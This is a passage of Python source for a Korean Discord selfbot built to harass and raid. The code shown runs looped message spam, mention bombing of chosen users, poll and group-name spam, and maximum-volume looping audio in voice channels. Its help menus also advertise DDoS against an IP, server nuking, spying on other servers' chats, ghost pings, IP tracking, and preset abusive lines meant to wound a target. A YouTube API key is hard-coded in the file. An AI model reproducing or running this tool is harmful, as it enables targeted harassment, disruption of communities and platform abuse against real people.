async def 근성중지(ctx):
    global 근성_loop, 근성_text, 근성_channel
    근성_loop = False
    근성_text = None
    근성_channel = None
    await ctx.send("``` ♱ 근성 스팸을 중지합니다. ♱ ```")

@bot.command()
async def 도배설정(ctx, seconds: float = None):
    global 도배_seconds
    if seconds is None:
        await ctx.send("``` ♱ 사용법: !도배설정 <초> ♱ ```")
        return
    도배_seconds = seconds
    await ctx.send(f"``` ♱ 도배 속도를 {seconds}초(으)로 설정했습니다. ♱ ```")

@bot.command()
async def 도배시작(ctx, *, text: str = None):
    global 도배_loop, 도배_text, 도배_channel
    if text is None:
        await ctx.send("``` ♱ 사용법: !도배시작 <문구> ♱ ```")
        return
    도배_channel = ctx.channel
    도배_text = text
    도배_loop = True
    await ctx.send(f"``` ♱ 도배 스패밍 시작. (간격: {도배_seconds}초) ♱ ```")

@bot.command()
async def 도배중지(ctx):
    global 도배_loop, 도배_text, 도배_channel
    도배_loop = False
    도배_text = None
    도배_channel = None
    await ctx.send("``` ♱ 도배를 중지합니다. ♱ ```")

@bot.command()
async def 멘션시작(ctx, member: discord.Member = None):
    global mention_loop, mention_target, mention_channel
    if member is None:
        await ctx.send("``` ♱ 사용법: !멘션시작 @유저 ♱ ```")
        return
    mention_target = member
    mention_channel = ctx.channel
    mention_loop = True
    await ctx.send(f"``` ♱ {member.name} 멘션도배시작. ♱ ```")

@bot.command()
async def 멘션중지(ctx):
    global mention_loop, mention_target, mention_channel
    target_name = mention_target.name if mention_target else ""
    mention_loop = False
    mention_target = None
    mention_channel = None
    if target_name:
        await ctx.send(f"``` ♱ {target_name} 멘션도배중지. ♱ ```")
    else:
        await ctx.send("``` ♱ 멘션도배중지. ♱ ```")

@bot.command()
async def 멘션설정(ctx, seconds: float = None):
    global mention_delay
    if seconds is None:
        await ctx.send("``` ♱ 사용법: !멘션설정 <초> ♱ ```")
        return
    mention_delay = seconds
    await ctx.send(f"``` ♱ 멘션 속도를 {seconds}초(으)로 맞췄습니다. ♱ ```")

@bot.command()
async def 입력시작(ctx):
    global typing_loop, typing_channel
    typing_channel = ctx.channel
    typing_loop = True
    await ctx.send("``` ♱ 입력 상태를 시작합니다. ♱ ```")

@bot.command()
async def 입력중지(ctx):
    global typing_loop, typing_channel
    typing_loop = False
    typing_channel = None
    await ctx.send("``` ♱ 입력 상태를 중지합니다. ♱ ```")

@bot.command()
async def 그룹설정(ctx, seconds: float = None):
    global group_seconds
    if seconds is None:
        await ctx.send("``` ♱ 사용법: !그룹설정 <초> ♱ ```")
        return
    group_seconds = seconds
    await ctx.send(f"``` ♱ 그룹 변경 속도를 {seconds}초(으)로 설정했습니다. ♱ ```")

@bot.command()
async def 그룹시작(ctx, *, group_name: str = None):
    global group_loop, group_name_val, group_channel
    if not isinstance(ctx.channel, discord.GroupChannel):
        await ctx.send("``` ♱ 이 명령어는 그룹 DM(채팅방) 안에서만 사용할 수 있습니다. ♱ ```")
        return
    if group_name is None:
        await ctx.send("``` ♱ 사용법: !그룹시작 <그룹이름> ♱ ```")
        return
    if group_loop:
        await ctx.send("``` ♱ 이미 그룹 이름 변경 도배가 진행 중입니다. ♱ ```")
        return
    group_name_val = group_name
    group_channel = ctx.channel
    group_loop = True
    await ctx.send(f"``` ♱ '{group_name}'(으)로 그룹 이름 변경을 시작합니다. (간격: {group_seconds}초) ♱ ```")

@bot.command()
async def 그룹중지(ctx):
    global group_loop, group_name_val, group_channel
    group_loop = False
    group_name_val = None
    group_channel = None
    await ctx.send("``` ♱ 그룹 이름 변경 도배를 중지합니다. ♱ ```")

@bot.command()
async def 장애타설정(ctx, speed: float = None):
    global jail_speed
    if speed is None:
        await ctx.send("``` ♱ 사용법: !장애타설정 <초> ♱ ```")
        return
    jail_speed = speed
    await ctx.send(f"``` ♱ 장애타 속도를 {speed}초로 맞췄습니다 ♱ ```")

@bot.command()
async def 장애타시작(ctx):
    global 장애타_루프, 장애타_channel
    장애타_channel = ctx.channel
    장애타_루프 = True
    await ctx.send("``` ♱ 장애타를 시작합니다 ♱ ```")

@bot.command()
async def 장애타중지(ctx):
    global 장애타_루프, 장애타_channel
    장애타_루프 = False
    장애타_channel = None
    await ctx.send("``` ♱ 장애타가 중지 되었습니다 ♱ ```")

@bot.command()
async def 멘션타설정(ctx, seconds: float = None):
    global mention_jail_speed
    if seconds is None:
        await ctx.send("``` ♱ 사용법: !멘션타설정 <초> ♱ ```")
        return
    mention_jail_speed = seconds
    await ctx.send(f"``` ♱ 멘션타 속도를 {seconds}초(으)로 설정완료 ♱ ```")

@bot.command()
async def 멘션타시작(ctx, user_id: int = None):
    global mention_jail_loop, mention_jail_target, mention_jail_channel
    if user_id is None:
        await ctx.send("``` ♱ 사용법: !멘션타시작 <유저ID> ♱ ```")
        return
    
    mention_jail_channel = ctx.channel
    mention_jail_target = user_id
    mention_jail_loop = True
    await ctx.send(f"``` ♱ {user_id} 멘션타 시작 <간격: {mention_jail_speed}초> ♱ ```")

@bot.command()
async def 멘션타중지(ctx):
    global mention_jail_loop, mention_jail_target, mention_jail_channel
    mention_jail_loop = False
    mention_jail_target = None
    mention_jail_channel = None
    await ctx.send("``` ♱ 멘션타를 중지합니다. ♱ ```")


@bot.command(name="랩설정")
async def rap_settings(ctx, seconds: float):
    global rap_speed
    if seconds <= 0:
        await ctx.send("``` ♱ 속도는 0초 보다 커야 합니다. ♱```")
        return

    rap_speed = seconds
    await ctx.send(f"``` ♱ 랩 전송 속도가 **{seconds}초**로 설정되었습니다. ♱```")



@bot.command(name="랩중지")
async def rap_stop(ctx):
    global rap_loop
    if not rap_loop:
        await ctx.send("``` ♱ 현재 진행 중인 랩이 없습니다. ♱```")
        return

    rap_loop = False
    await ctx.send("``` ♱ 랩을 중지합니다. ♱```")


@bot.command(name="랩")
async def rap_start(ctx, user: discord.Member):
    global rap_loop, rap_target, rap_channel
    if rap_loop:
        await ctx.send("``` ♱ 이미 랩이 진행 중입니다. ♱```")
        return

    rap_target = user.id
    rap_channel = ctx.channel
    rap_loop = True
    await ctx.send(f"``` ♱ {user.mention}님을 향한 랩을 시작합니다. ♱```")


@bot.command(name="통방입장")
async def enter_vc(ctx, channel_id: int = None):
    message = ctx.message
    
    target_channel = None
    if channel_id:
        target_channel = bot.get_channel(channel_id)
        if not target_channel or not isinstance(target_channel, discord.VoiceChannel):
            await ctx.send("``` ♱ 유효한 음성 채널 아이디가 아닙니다. ♱ ```")
            return
    else:
        if isinstance(message.channel, discord.DMChannel) or hasattr(message.channel, "recipients"):
            target_channel = message.channel
        else:
            if not message.author.voice or not message.author.voice.channel:
                await ctx.send("``` ♱ 유저 본인이 음성 채널에 들어가 있거나, 채널을 찾을 수 없습니다. ♱ ```")
                return
            target_channel = message.author.voice.channel

    key = message.channel.id if (isinstance(message.channel, discord.DMChannel) or hasattr(message.channel, "recipients")) else message.guild.id

    if ctx.voice_client and ctx.voice_client.is_connected():
        if ctx.voice_client.channel.id == target_channel.id:
            await ctx.send(f"``` ♱ 이미 해당 채널({target_channel.name})에 연결되어 있습니다. ♱ ```")
            return
        else:
            await ctx.voice_client.move_to(target_channel)
            voice_clients[key] = ctx.voice_client
            connection_flags[key] = True # 재연결 허용 플래그 켜기
            await ctx.send(f"``` ♱ 지정된 채널({target_channel.name})로 이동했습니다. ♱ ```")
            return

    try:
        vc = await target_channel.connect(timeout=60.0, reconnect=True)
        voice_clients[key] = vc
        connection_flags[key] = True # 재연결 허용 플래그 켜기
        await ctx.send(f"``` ♱ 지정된 채널({target_channel.name})에 입장했습니다. ♱ ```")
        
        async def keep_connection():
            while connection_flags.get(key, False) and (vc and vc.is_connected()):
                try:
                    if vc and not vc.is_connected():
                        await vc.connect(timeout=60.0, reconnect=True)
                except Exception:
                    pass
                await asyncio.sleep(10)

        bot.loop.create_task(keep_connection())
                
    except Exception as e:
        await ctx.send(f"``` ♱ 통방 입장 및 유지 실패: {e} ♱ ```")

@bot.command()
async def 통방퇴장(ctx):
    try:
        disconnected = False
        key = ctx.channel.id if (isinstance(ctx.channel, discord.DMChannel) or hasattr(ctx.channel, "recipients")) else ctx.guild.id

        # 1. 재연결 및 오디오 재생 플래그를 모두 끔으로써 백그라운드 루프 강제 종료
        if key in connection_flags:
            connection_flags[key] = False
        if key in audio_players:
            audio_players[key] = False

        if bot.voice_clients:
            for vc in list(bot.voice_clients):
                if vc.is_connected():
                    if not ctx.guild or (hasattr(vc, 'guild') and vc.guild and vc.guild.id == ctx.guild.id):
                        if vc.is_playing():
                            vc.stop()
                        await vc.disconnect()
                        if hasattr(vc, 'guild') and vc.guild:
                            try:
                                remove_voice_backup(vc.guild.id)
                            except:
                                pass
                        disconnected = True

        if hasattr(bot, 'user') and bot.user.voice:
            try:
                await bot.http.handler.client.change_voice_state(channel_id=None)
                disconnected = True
            except:
                pass

        if disconnected:
            await ctx.send("``` ♱ 통방(서버/그룹)에서 퇴장 및 백업이 해제되었습니다. ♱ ```")
        else:
            await ctx.send("``` ♱ 현재 접속 중인 통방이나 그룹 통화가 없습니다. ♱ ```")

    except Exception as e:
        await ctx.send(f"``` ♱ 퇴장 중 오류 발생: {e} ♱ ```")

@bot.command(name="귀갱시작")
async def start_earrape(ctx):
    message = ctx.message
    channel_id = message.channel.id if hasattr(message.channel, "recipients") else message.guild.id
    vc = voice_clients.get(channel_id) or ctx.voice_client
    
    if not vc or not vc.is_connected():
        return await ctx.send("``` ♱ 먼저 !!통방입장 명령어로 채널을 백업해주세요. ♱ ```")
        
    if not os.path.exists(AUDIO_FILE_PATH):
        return await ctx.send("``` ♱ 오디오 파일을 찾을 수 없습니다. ♱ ```")

    target_channel = vc.channel
    audio_players[channel_id] = True

    try:
        if vc.is_playing():
            vc.stop()

        ffmpeg_options = {
            'before_options': '-stream_loop -1', 
            'options': "-vn -ac 2 -ar 48000 -filter:a 'volume=256, apulsator=hz=3:amount=0.7'"
        }

        async def stream_loop_manager():
            nonlocal vc
            # 루프 조건에 audio_players[channel_id] 체크 추가
            while audio_players.get(channel_id, False):
                try:
                    # 플래그가 꺼졌다면 즉시 탈출
                    if not audio_players.get(channel_id, False):
                        break

                    if not vc or not vc.is_connected() or vc.channel is None:
                        # 통방퇴장 등으로 나간 상태에서 루프가 돌며 재연결하는 것 방지
                        if not audio_players.get(channel_id, False):
                            break
                        vc = await target_channel.connect(timeout=30.0, reconnect=True)
                        
                        if hasattr(message.channel, "recipients"):
                            voice_clients[message.channel.id] = vc
                        else:
                            voice_clients[message.guild.id] = vc

                    if not audio_players.get(channel_id, False):
                        break

                    if not vc.is_playing():
                        audio_source = discord.FFmpegPCMAudio(AUDIO_FILE_PATH, **ffmpeg_options)
                        transformed_source = discord.PCMVolumeTransformer(audio_source, volume=1.8)
                        
                        vc.play(transformed_source)
                        
                except Exception as e:
                    print(f"[귀갱 에러 발생]: {e}")
                
                await asyncio.sleep(1)

        bot.loop.create_task(stream_loop_manager())
        await ctx.send("``` ♱ [MAX] 볼륨 최대 한계치 무한 반복 귀갱 송출을 시작합니다. ♱ ```")

    except Exception as e:
        await ctx.send(f"``` ♱ 귀갱 송출 실패: {e} ♱ ```")

@bot.command(name="귀갱중지")
async def stop_earrape(ctx):
    message = ctx.message
    channel_id = message.channel.id if hasattr(message.channel, "recipients") else message.guild.id
    vc = voice_clients.get(channel_id) or ctx.voice_client
    
    # 플래그를 False로 확실하게 변경
    if channel_id in audio_players:
        audio_players[channel_id] = False
        del audio_players[channel_id]
        
    if vc and vc.is_playing():
        vc.stop()
        await ctx.send("``` ♱ 송출을 즉시 중지했습니다. ♱ ```")
    else:
        await ctx.send("``` ♱ 현재 송출 중인 오디오가 없습니다. ♱ ```")

@bot.command(name="투표설정")
async def 투표설정(ctx, interval: float = None):
    if interval is None:
        await ctx.send("``` ♱ 사용법: !투표설정 <초> (예: !투표설정 1.5) ♱ ```")
        return

    vote_config["interval"] = interval
    await ctx.send(f"``` ♱ 투표 생성 간격이 {interval}초로 설정되었습니다. ♱ ```")

@bot.command(name="투표시작")
async def 투표시작(ctx, title: str = None, *options):
    if not title:
        await ctx.send("``` ♱ 사용법: !투표시작 <투표제목> [보기1] [보기2] ... ♱ ```")
        return

    if vote_config["is_running"]:
        await ctx.send("``` ♱ 이미 투표가 진행 중입니다. !투표중지 로 먼저 멈춰주세요. ♱ ```")
        return

    if not options:
        options = (
            "나이프 찬양해라 ㅋㅋ",
            "나이프 업 ㅋㅋ",
            "심하게까부네 ㅋㅋ",
            "절대쉬지마라 ㅋㅋ",
            "쉬면 지는거야 ㅋㅋ",
        )

    vote_config["is_running"] = True
    vote_config["tasks"] = []

    task = bot.loop.create_task(vote_generator_loop(ctx, title, options))
    vote_config["tasks"].append(task)

    await ctx.send(f"``` ♱ 투표 생성을 시작합니다. (제목: {title}) ♱ ```")

@bot.command(name="투표중지")
async def 투표중지(ctx):
    if not vote_config["is_running"]:
        await ctx.send("``` ♱ 진행 중인 투표가 없습니다. ♱ ```")
        return

    vote_config["is_running"] = False
    for task in vote_config["tasks"]:
        if not task.done():
            task.cancel()
    vote_config["tasks"].clear()

    await ctx.send("``` ♱ 투표 중지됨 ♱ ```")

async def vote_generator_loop(ctx, title, options):
    try:
        while vote_config["is_running"]:
            rand_num = random.randint(100000, 999999)
            poll_title = f"{title} {rand_num}"

            poll = discord.Poll(question=poll_title, duration=datetime.timedelta(hours=24))
            
            for opt in options:
                poll.add_answer(text=opt)

            await ctx.send(poll=poll)

            await asyncio.sleep(vote_config["interval"]) 
            
    except asyncio.CancelledError:
        pass
    except discord.HTTPException as e:
        print(f"디스코드 API 오류: {e}")
        await asyncio.sleep(2)
    except Exception as e:
        print(f"투표 루프 오류 발생: {e}")

@bot.command()
async def 도움말(ctx):
    msg = (
        "```ini\n"
        "♱ ⚡ 나이프 selfbot | 도움말 카테고리 목록 | Prefix: !\n\n"
        "원하시는 카테고리 명령어를 입력해주세요\n\n"
        "[!]타겟명령어      - 타겟 명령어 안내\n\n"
        "[!]근성명령어      - 근성 명령어 안내\n\n"
        "[!]서버관리명령어   - 서버 관리 명령어 안내\n\n"
        "[!]정보명령어      - 정보 명령어 안내\n\n"
        "[!]자동화명령어    - 자동화 명령어 안내\n\n"
        "[!]따라하기명령어   - 따라하기 명령어 안내\n\n"
        "[!]유틸리티명령어1  - 유틸리티 명령어 1 안내\n\n"
        "[!]유틸리티명령어2  - 유틸리티 명령어 2 안내\n\n"
        "[!]상태명령어      - 상태 명령어 안내\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 타겟명령어(ctx):
    msg = (
        "```ini\n"
        "♱ 🎯 기본 설정 및 제어 명령어 목록\n\n"
        "기본 설정 및 제어 명령어:\n"
        "[!]타겟 @유저         — 대상 유저 고정\n"
        "[!]타겟해제           - 대상 유저 고정 해제\n"
        "[!]디도스 <아이피>     - 아이피에다가 어택 공격\n"
        "[!]디도스설정 <초>     - 디도스 속도 조절\n"
        "[!]디도스중지          - 아이피 어택 공격 중지\n"
        "[!]디도스상태          - 현재 디도스 상태 표시\n"
        "[!]중단              — 모든 기능 일괄 강제 중지 및 타겟 해제\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 근성명령어(ctx):
    msg = (
        "```ini\n"
        "♱ 💥 근성 명령어 목록\n\n"
        "근성 명령어:\n"
        "[!]근성설정 <초>        - 무한 근성 폭격 속도 설정\n"
        "[!]근성시작 <문구>      — 무한 근성 폭격\n"
        "[!]근성중지             — 무한 근성 폭격 멈춤\n"
        "[!]도배설정 <초>        - 채팅방 무한 도배 속도 설정\n"
        "[!]도배시작 <문구>      — 현재 채팅방 무한 도배 \n"
        "[!]도배중지             — 채널 무한 도배 멈춤\n"
        "[!]멘션시작 <@유저>     - 멘션도배시작\n"
        "[!]멘션중지 <@유저>     - 멘션도배중지\n"
        "[!]멘션설정 <초>        - 멘션속조절\n"
        "[!]그룹설정 <초>        - 그룹 이름 변경 도배 속도 설정\n"
        "[!]그룹시작 <문구>      — 그룹 이름 변경 도배\n"
        "[!]그룹중지             — 그룹 이름 변경 도배중지\n"
        "[!]투표설정 <초>        - 투표 도배 속도 조절\n"
        "[!]투표시작 <제목>       - 투표 도배 시작\n"
        "[!]투표중지             - 투표 도배 중지\n"
        "[!]입력시작             — 채널에서 내가 계속 타이핑 중인 상태 유지\n"
        "[!]입력중지             — 타이핑 중 상태 고정 해제\n"
        "[!]장애타설정 <초>      — 장애타 속도 조정\n" 
        "[!]장애타시작           — 지정한 매운맛장애타 문구 무한 순환 연타\n"
        "[!]장애타중지           — 장애타 무한 연타 중단\n"
        "[!]멘션타설정 <초>       - 멘션타 속도 조절\n"
        "[!]멘션타시작 <유저id>    - 유저에게 멘션 장애타 시작\n"
        "[!]멘션타중지            - 멘션 장애타 중지\n"
        "[!]랩 <유저id>          - 유저에게 랩 폭격\n"
        "[!]랩설정 <초>          - 랩 속도조절\n"
        "[!]랩중지              - 랩 중지\n"
        "[!]귀갱시작             - 귀갱 증폭 소리 시작\n"
        "[!]귀갱중지             - 귀갱 증폭 소리 중지\n"
        "[!]통방입장 <음성채널id>  - 음성채널통방입장\n"
        "[!]통방퇴장            - 음성채널퇴장\n"
        "[!]시작설정 <초>        - 시작의 속도 조정\n"
        "[!]시작               — 미리 저장된 악성 멘탈 타격 대사 무한 난사\n"
        "[!]멈춤               — 악성 멘탈 타격 도배 중지\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 서버관리명령어(ctx):
    msg = (
        "```ini\n"
        "♱ 🛡️ 서버 관리 명령어 목록\n\n"
        "[!]역할지급 <@유저> <역할이름>   — 자동 역할 지급\n"
        "[!]역할해제 <@유저> <역할이름>   - 자동 역할 해제\n"
        "[!]역할목록                - 서버에 있는 역할 목록 표시\n"
        "[!]역할생성 <이름> <개수>     - 지정한 이름으로 정한 개수만큼 역할생성\n"
        "[!]채널생성 <이름> <개수>     - 지정한 이름으로 정한 개수만큼 채널생성\n"
        "[!]음성채널생성 <이름> <개수> - 지정한 이름으로 정한 개수만큼 음성채널생성\n"
        "[!]닉 <@유저> <변경할 닉>   — 닉네임 변경\n"
        "[!]킥 <@유저>              — 사용자 강퇴\n"
        "[!]밴 <@유저>              — 사용자 차단\n"
        "[!]슬로우모드 <초>           — 슬로우모드 설정\n"
        "[!]슬로우모드해제            - 슬로우모드 설정해제\n"
        "[!]탐아 <분> <@유저>         - 유저를 타임아웃합니다\n"
        "[!]탐아해제 <@유저>          - 유저의 타임아웃을 해제합니다\n"
        "[!]서버복사                - 서버의 채널,카테고리,역할등을 복사합니다\n"
        "[!]서버복구 <서버id>        - 복사해놓았던 서버를 복구(복사)합니다\n"
        "[!]테러                  — 채널 초기화\n"
        "[!]누크                  - 서버 테러\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 정보명령어(ctx):
    msg = (
        "```ini\n"
        "♱ 💡 정보 명령어 목록\n\n"
        "[!]가동시간                - 가동된 시각 알림\n"
        "[!]아이피 <아이피>          - 아이피 정말 추적\n"
        "[!]스파이시작 <id>          - 다른 서버의 대화를 채널로 전송\n"
        "[!]스파이중지                - 스파이를 중지\n"
        "[!]번역 <문장>             - 문장을 한국어 <-> 영어 (으)로 번역합니다\n"
        "[!]내정보                   - 서버 수 , 아이디 , 사용자명를 조회합니다\n"
        "[!]시간                   - 날짜 및 시간을 출력합니다\n"
        "[!]핑                     - 디스코드와의 핑을 측정합니다\n"
        "[!]서버정보                — 현재 입장해 있는 서버의 이름과 유저 수 조회\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 자동화명령어(ctx):
    msg = (
        "```ini\n"
        "♱ ⚙️ 자동화 명령어 목록\n\n"
        "[!]답장등록 <단어> <답장>     - 단어 전송 시 자동으로 답장합니다\n"
        "[!]답장켜기                - 답장 기능을 킵니다\n"
        "[!]답장끄기                - 답장 기능을 끕니다\n"
        "[!]잠수 <멘트>             - DM, 멘션, 답장 시 멘트를 전송합니다\n"
        "[!]잠수해제                - 작동 중인 잠수 모드를 해제합니다\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 따라하기명령어(ctx):
    msg = (
        "```ini\n"
        "♱ 🎭 따라하기 명령어 목록\n\n"
        "[!]카운터시작 <유저id>        — 대상을 부르며 즉시 자동 반박 가동\n"
        "[!]카운터중지                — 자동 반박 종료\n"
        "[!]따라하기시작 <유저id>      — 멘션 대상을 부르며 똑같이 카피 시작\n"
        "[!]따라하기중지              — 앵무새 카피 모드 종료\n"
        "[!]스마트따라하기시작 <유저id>  — 대사 사이에 'ㅋ'를 찢어 넣으며 약 올리기\n"
        "[!]스마트따라하기중지          — 스마트 따라하기 종료\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 유틸리티명령어1(ctx):
    msg = (
        "```ini\n"
        "♱ 🛠️ 유틸리티 명령어 1 목록\n\n"
        "[!]큰글씨                - 말 할때마다 큰 글씨로 수정\n"
        "[!]작은글씨               - 말 할때마다 작은 글씨로 수정\n"
        "[!]진한글씨               - 말 할때마다 진한글씨로 수정\n"
        "[!]글씨중단               - 말 수정 중단\n"
        "[!]유저리액션시작 <@유저>    — 멘션한 타겟 유저의 메시지마다 이모지 추격\n"
        "[!]유저리액션중지            — 지정 이모지 자동 추격 끄기\n"
        "[!]반응변경 <이모지>        — 유저리액션 기능에서 달아줄 이모지 종류 변경\n"
        "[!]청소 <개수>              — 내 개인 DM방에서 내가 쓴 메시지를 적은 개수만큼 강제 삭제\n"
        "[!]그룹정리 <개수>           - 내 개인 DM방에서 가장 옛날에 가입되있는 방들을 순서로 나감\n"
        "[!]채널검색 <이름>          - 검색한 채널에 정보를 보여줍니다\n"
        "[!]고스트핑 <@유저> <회>     — 빛의 속도로 태그하고 지워 알림 테러\n"
        "[!]빈메시지                — 투명 유니코드 공백 메시지 송출\n"
        "[!]채널비우기              — 투명 줄바꿈 벽을 보내 기존 채팅 기록 밀어버리기\n"
        "[!]숨겨진핑                — 스포일러 뒤에 에브리원 핑 숨겨서 전송\n"
        "[!]숨겨진전체핑            — 스포일러 뒤에 히어 핑 숨겨서 전송\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 유틸리티명령어2(ctx):
    msg = (
        "```ini\n"
        "♱ 🛠️ 유틸리티 명령어 2 목록\n\n"
        "[!]상메 <내용>             - 상태메시지를 변경합니다\n"
        "[!]상메삭제                - 상태메시지를 삭제합니다\n"
        "[!]대명사 <문구>           - 원하는 문구로 대명사 변경\n"
        "[!]대명사삭제              - 대명사를 삭제합니다\n"
        "[!]유저정보 <@유저>        — 상대방의 디스코드 닉네임과 고유 ID 조회\n"
        "[!]프사훔치기 <@유저>      — 상대방 프로필 사진의 원본 고화질 링크 탈취\n"
        "[!]pfp <메세지링크>       - 프로필 사진 변경\n"
        "[!]계좌설정 <내용>         — 돈 독촉용 내 계좌번호나 문구 임시 저장\n"
        "[!]계좌                    — 등록해둔 내 계좌 문구를 채팅창에 출력\n"
        "[!]컷 <유저id>              — 상대방을 초를 세서 컷을 냄\n"
        "[!]컷중지                  - 진행중인 컷을 중지합니다\n"
        "[!]접두사 <기호>           — 실시간으로 셀프봇 명령어를 켜는 접두사 변경\n"
        "[!]삭제스나이프            — 타겟이 지워버린 가장 최근 메시지 박제\n"
        "[!]수정스나이프            — 타겟이 수정한 메시지의 수정 전 원본 폭로\n"
        "```"
    )
    await ctx.send(msg)

@bot.command()
async def 상태명령어(ctx):
    msg = (
        "```ini\n"
        "♱ 🛑 상태 명령어 목록\n\n"
        "[!]rpc설정 <초>           - 활동 시간을 사용자 지정으로 설정합니다 (최대 315360000시간)\n"
        "[!]방송 <이름>             - 방송 중으로 상태창을 변경합니다\n"
        "[!]활동 <이름>             - 하는 중으로 상태창을 변경합니다\n"
        "[!]시청 <이름>             - 시청 중으로 상태창을 변경합니다\n"
        "[!]듣기 <이름>             - 듣는 중으로 상태창을 변경합니다\n"
        "[!]상태초기화               - 상태창이 초기화됩니다\n"
        "```"
    )
    await ctx.send(msg)

@bot.command(name="명령어")
async def 명령어(ctx):
    await 도움말(ctx)

@bot.command()
async def 타겟(ctx, member: discord.Member = None):
    global target_id, mimic_target_id, reaction_target_id, counter_target_id
    if member is None:
        await ctx.send("``` ♱ 타겟으로 지정할 유저를 멘션해주세요. ♱ ```")
        return
    
    target_id = member.id
    mimic_target_id = str(member.id)
    reaction_target_id = str(member.id)
    counter_target_id = str(member.id)
    await ctx.send(f"``` ♱ {member.name} ({target_id}) 전면 조지기 시작. ♱ ```")

@bot.command()
async def 타겟해제(ctx):
    global target_id, mimic_target_id, reaction_target_id, counter_target_id
    global mimic_target_name, reaction_target_name, counter_target_name

    target_id = None
    mimic_target_id = None
    reaction_target_id = None
    counter_target_id = None
    mimic_target_name = None
    reaction_target_name = None
    counter_target_name = None

    await ctx.send("``` ♱ 지정된 타겟이 해제되었습니다. ♱ ```")


@bot.command()
async def 중단(ctx):
    global group_loop, 근성_loop, 도배_loop
    global mimic_strict_active, smart_mimic_active, is_reaction_running
    global mimic_target_id, reaction_target_id, vote_loop
    global mimic_active, smart_mimic, reaction_active, auto_emoji
    global typing_active, mentall_loop, zomb_loop, best_loop, group_create_loop, counter_loop, user_reaction_loop
    global target_id, counter_target_id, mimic_target_name, reaction_target_name, counter_target_name

    group_loop = False
    근성_loop = False
    도배_loop = False
    mimic_strict_active = False
    smart_mimic_active = False
    is_reaction_running = False
    vote_loop = False
    mimic_active = False
    smart_mimic = False
    reaction_active = False
    auto_emoji = False
    typing_active = False
    mentall_loop = False
    zomb_loop = False
    best_loop = False
    group_create_loop = False
    counter_loop = False
    user_reaction_loop = False

    target_id = None
    mimic_target_id = None
    reaction_target_id = None
    counter_target_id = None
    mimic_target_name = None
    reaction_target_name = None
    counter_target_name = None

    await ctx.send("``` ♱ 모든 기능이 일괄 강제로 중지 되었으며 타겟이 해제되었습니다. ♱ ```")


YOUTUBE_API_KEY = "AIzaSyDZtUh-PsZX7vBx31J_hXyr0LEumy4O23o"

@bot.command()
async def 채널검색(ctx, *, query: str):
    await ctx.send(f"``` ♱ 🔍 '{query}' 채널 정보 검색 중... ♱ ```")
    
    try:
        youtube = build('youtube', 'v3', developerKey=YOUTUBE_API_KEY)
        
        search_response = youtube.search().list(
            q=query,
            part='snippet',
            type='channel',
            maxResults=1
        ).execute()
        
        if not search_response.get('items'):
            await ctx.send("``` ♱ 검색된 채널이 없습니다. ♱ ```")
            return
            
        channel_item = search_response['items'][0]
        channel_id = channel_item['snippet']['channelId']
        channel_name = channel_item['snippet']['title']
        thumbnail = channel_item['snippet']['thumbnails']['high']['url']
        channel_url = f"https://www.youtube.com/channel/{channel_id}"
        
        playlist_response = youtube.channels().list(
            id=channel_id,
            part='contentDetails'
        ).execute()
        
        uploads_playlist_id = playlist_response['items'][0]['contentDetails']['relatedPlaylists']['uploads']
        
        playlist_items = youtube.playlistItems().list(
            playlistId=uploads_playlist_id,
            part='snippet',
            maxResults=1
        ).execute()
        
        latest_video = playlist_items['items'][0]['snippet']
        latest_video_title = latest_video['title']
        video_id = latest_video['resourceId']['videoId']
        latest_video_url = f"https://www.youtube.com/watch?v={video_id}"
        
        embed_text = (
            f"📺 **[채널 정보: {channel_name}]({channel_url})**\n"
            f"• **가장 최근 영상:** {latest_video_title}\n"
            f"• **영상 바로가기:** {latest_video_url}\n"
            f"• **채널 썸네일:** {thumbnail}"
        )
        
        await ctx.send(embed_text)
        
    except Exception as e:
        await ctx.send(f"``` ♱ 정보를 가져오지 못했습니다: {e} ♱ ```")

@bot.command(name='서버나가기')
async def leave_guild(ctx):
    guild = ctx.guild
    if guild is None:
        await ctx.send("``` ♱ 이 명령어는 서버 안에서만 사용할 수 있습니다. ♱ ```")
        return
    
    try:
        await ctx.send(f"``` ♱ '{guild.name}' 서버 퇴장. ♱ ```")
        await guild.leave()
    except Exception as e:
        await ctx.send(f"``` ♱ 오류 발생: {e} ♱ ```")

@bot.command(name='그룹나가기')
async def leave_group(ctx):
    channel = ctx.channel
    
    try:
        if isinstance(channel, discord.GroupChannel):
            await ctx.send("``` ♱ 그룹 채팅방 퇴장. ♱ ```")
            await channel.leave()
        elif isinstance(channel, discord.DMChannel):
            await ctx.send("``` ♱ DM 채널은 나갈 수 없습니다. ♱ ```")
        else:
            await ctx.send("``` ♱ 그룹 채팅방에서만 사용할 수 있는 명령어입니다. ♱ ```")
    except Exception as e:
        await ctx.send(f"``` ♱ 오류 발생: {e} ♱ ```")

@bot.command(name="아이피")
async def 아이피(ctx, ip_address: str = None):
    if ip_address is None:
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get("https://api.ipify.org?format=json") as resp:
                    if resp.status == 200:
                        data = await resp.json()
                        ip_address = data.get("ip")
        except:
            pass
            
    if ip_address is None:
        await ctx.send("``` ♱ Usage: !아이피 <IP> (또는 봇의 공인 IP 조회 실패) ♱ ```")
        return
    
    data = None
    
    try:
        fields = "status,message,query,country,regionName,city,zip,isp,as,timezone,hosting,mobile,proxy,lat,lon"
        async with aiohttp.ClientSession() as session:
            async with session.get(f"http://ip-api.com/json/{ip_address}?fields={fields}") as resp:
                if resp.status == 200:
                    res_data = await resp.json()
                    if res_data.get("status") == "success":
                        data = res_data
    except:
        pass
        
    if not data:
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(f"https://ipapi.co/{ip_address}/json/") as resp:
                    if resp.status == 200:
                        res_data = await resp.json()
                        if "error" not in res_data:
                            data = {
                                "query": res_data.get("ip", ip_address),
                                "country": res_data.get("country_name", "Unknown"),
                                "regionName": res_data.get("region", "Unknown"),
                                "city": res_data.get("city", "Unknown"),
                                "zip": res_data.get("postal", "Unknown"),
                                "isp": res_data.get("org", "Unknown"),
                                "as": res_data.get("asn", "Unknown"),
                                "timezone": res_data.get("timezone", "Unknown"),
                                "hosting": False,
